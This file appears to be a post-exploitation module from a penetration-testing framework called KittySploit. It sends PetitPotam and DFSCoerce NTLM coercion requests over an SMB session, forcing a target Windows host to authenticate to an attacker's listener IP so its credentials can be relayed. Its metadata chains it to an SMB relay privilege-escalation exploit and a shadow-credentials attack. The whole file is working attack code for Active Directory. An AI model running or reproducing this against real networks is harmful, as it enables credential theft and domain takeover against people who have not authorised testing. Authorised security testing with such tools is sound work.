#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NTLM coercion from an SMB session (native DCE/RPC — pysmb, no impacket).

Supports PetitPotam (EfsRpc) and DFSCoerce; use with SMB/HTTP relay listeners.
"""

from __future__ import annotations

from kittysploit import *
from lib.protocols.samr.coerce.dfscoerce import dfscoerce_coerce
from lib.protocols.samr.coerce.petitpotam import petitpotam_coerce
from lib.protocols.smb.smb_session_mixin import SMBSessionMixin


class Module(Post, SMBSessionMixin):
    __info__ = {
        "name": "NTLM Coercion (native)",
        "description": (
            "Send PetitPotam or DFSCoerce coercion primitives using SMB session "
            "credentials. Does not require impacket on the operator host."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.SMB,
        "tags": ["ad", "smb", "coercion", "petitpotam", "ntlm", "native"],
        "agent": {
            "risk": "intrusive",
            "effects": ["credential_coercion"],
            "approval_required": True,
            "chain": {
                "suggested_followups": [
                    "post/shell/windows/exploits/cve_2026_26128_smb_relay_privesc",
                    "post/ldap/shadow_credentials_auto",
                ],
            },
        },
    }

    coerce_target = OptString("", "Host to coerce (default: SMB session target)", False)
    listener_ip = OptString("", "Attacker listener IP for UNC callback", True)
    domain = OptString("", "AD domain", False)
    username = OptString("", "SMB user (default: session)", False)
    password = OptString("", "Password (default: session)", False)
    dc_ip = OptString("", "DC IP for RPC binding", False)
    methods = OptString("petitpotam,dfscoerce", "Methods to try", False)
    dry_run = OptBool(False, "Print plan only", False)

    def run(self):
        conn = self.get_smb_connection()
        host = str(self.coerce_target or getattr(conn, "remote_host", "") or "").strip()
        listener = str(self.listener_ip or "").strip()
        if not host or not listener:
            print_error("coerce_target and listener_ip required")
            return False

        user = str(self.username or "").strip()
        pwd = str(self.password or "")
        dom = str(self.domain or "").strip()
        if not user and conn:
            user = getattr(conn, "username", "") or "guest"
        if not dom and conn:
            dom = getattr(conn, "domain", "") or "WORKGROUP"
        dc = str(self.dc_ip or "").strip() or host

        methods = [m.strip().lower() for m in str(self.methods or "").split(",") if m.strip()]
        dispatch = {
            "petitpotam": ("PetitPotam", petitpotam_coerce),
            "dfscoerce": ("DFSCoerce", dfscoerce_coerce),
        }

        print_info("=" * 80)
        print_status(f"Coerce {host} → \\\\{listener}\\share (native)")
        if self.dry_run:
            print_warning("dry_run — skipped RPC calls")
            return True

        results = {}
        for name in methods:
            label, fn = dispatch.get(name, (None, None))
            if not fn:
                print_warning(f"Unknown method {name}")
                continue
            print_status(f"Trying {label}...")
            try:
                ok = fn(username=user, password=pwd, domain=dom, dc_ip=dc, listener=listener, target=host)
                results[name] = bool(ok)
                if ok:
                    print_success(f"{label} coerce sent")
            except Exception as exc:
                print_error(f"{label} failed: {exc}")
                results[name] = False

        return self.module_result(success=any(results.values()), data=results)